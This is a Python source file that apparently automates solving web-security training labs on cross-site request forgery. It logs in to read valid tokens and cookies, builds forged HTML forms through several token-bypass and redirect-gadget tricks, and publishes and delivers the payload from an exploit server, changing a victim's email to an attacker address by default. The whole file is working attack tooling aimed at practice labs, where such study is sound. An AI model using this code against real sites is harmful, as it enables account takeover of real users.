from __future__ import annotations

import argparse
import sys

from ..client import base_parser, kv, origin
from .. import exploit_server
from . import bypasses
from .account import Account


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", help="exploit server URL")
    ap.add_argument("--bypass", choices=list(bypasses.BY_NAME))
    ap.add_argument("--action", default="/my-account/change-email", help="forged form action path")
    ap.add_argument("--field", action="append", metavar="KEY=VALUE", help="forged form field, repeatable (default email=attacker@evil-user.net)")
    ap.add_argument("--token-name", default="csrf", help="CSRF token field and duplicated-cookie name")
    ap.add_argument("--cookie-name", default="csrfKey", help="non-session cookie the token is tied to")
    ap.add_argument("--token-path", default="/my-account", help="page to read a valid token from")
    ap.add_argument("--login", nargs=2, metavar=("USER", "PASS"), default=["wiener", "peter"])
    ap.add_argument("--login-path", default="/login")
    ap.add_argument("--redirect", default="/post/comment/confirmation", help="client-side redirect gadget path")
    ap.add_argument("--redirect-param", default="postId", help="parameter the redirect gadget builds the path from")
    ap.add_argument("--traversal", default="1/../..", help="path traversal prefix reaching the site root")
    ap.add_argument("--payload", metavar="HTML", help="fully custom exploit body")
    ap.add_argument("--no-deliver", action="store_true")
    return ap


def solve(args: argparse.Namespace) -> tuple[str, str]:
    lab = origin(args.url)
    if args.payload is not None:
        body = args.payload
    else:
        if args.bypass is None:
            sys.exit("--bypass or --payload required")
        bypass = bypasses.BY_NAME[args.bypass]
        env = bypasses.Env(
            lab=lab,
            action=args.action,
            fields=kv(args.field or ["email=attacker@evil-user.net"]),
            token_name=args.token_name,
            cookie_name=args.cookie_name,
            redirect=args.redirect,
            redirect_param=args.redirect_param,
            traversal=args.traversal,
        )
        if bypass.needs_token or bypass.needs_cookie:
            with Account(lab, *args.login, args.login_path) as acct:
                acct.login()
                env.token_value = acct.token(args.token_path)
                if bypass.needs_cookie:
                    env.cookie_value = acct.cookie(args.cookie_name)
        body = bypass.build(env).html()
    url = exploit_server.publish(args.exploit, body, deliver=not args.no_deliver)
    return url, body


def report(result: tuple[str, str]) -> None:
    url, body = result
    print("exploit published & delivered:", url)
    print("body:")
    print(body)


def main() -> None:
    report(solve(arg_parser().parse_args()))


if __name__ == "__main__":
    main()
